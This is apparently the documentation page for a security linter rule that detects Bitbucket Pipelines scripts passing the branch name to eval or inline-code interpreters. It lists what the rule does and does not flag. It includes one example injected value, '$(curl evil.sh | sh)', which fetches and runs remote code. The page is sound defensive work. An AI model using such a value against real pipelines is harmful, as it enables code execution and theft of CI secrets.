---
id: bitbucket-pipelines-script-injection
title: bitbucket-pipelines-script-injection
description: "A Bitbucket Pipelines script passes the branch name to eval or inline code, which parses it as commands."
checker: security
group: "Rules"
impact: high
fixable: manual
---

## What it flags

A `script:` or `after-script:` line of a `step:` anywhere in `bitbucket-pipelines.yml` (default, branches, pull-requests, tags, custom, parallel and stage pipelines, and `definitions:`) that hands `$BITBUCKET_BRANCH` to a command that parses it as code. The shell expands the variable, so a plain `echo "$VAR"` or `git checkout "$VAR"` only passes text and is not reported. The risk is a second parse: `eval` re-reads all its arguments as commands, and `sh -c`, `bash -c`, `python -c`, `node -e`, `ruby -e`, `perl -e`, `php -r` and `pwsh -Command` read their next argument as code, so a value such as `$(curl evil.sh | sh)` runs. [Bitbucket docs](https://support.atlassian.com/bitbucket-cloud/docs/variables-and-secrets/)

Not flagged: the variable in single quotes or escaped (`\$VAR`), so the inner shell reads it from the environment; the variable passed as a later argument (`sh -c 'echo "$1"' _ "$VAR"`); `eval` inside a string or after another command on the same line; text inside `$(...)` or backticks, unless an `echo` or `printf` there prints it back into the code; and scripts that span lines with a trailing backslash. YAML anchors and aliases are not expanded. Pipe `variables:` are not checked.

```yaml
script:
  - ./deploy.sh "$BITBUCKET_BRANCH"
```

This rule is hidden by default: its precision on projects Loadwise was not tuned on is not yet proven. Its findings appear with `--all-findings` and in `loadwise agent triage --include-review-first`, which lists findings the rule marks `confidence: "confirmed"` first. Set it to `"warn"` or `"error"` under `rules` in the Loadwise config to show it by default. See [Rules hidden by default](/false-positives#rules-hidden-by-default).

## Configuration

Set the rule to `"off"` in `loadwise.config.json` to drop its findings:

```json
{
  "rules": { "bitbucket-pipelines-script-injection": "off" }
}
```
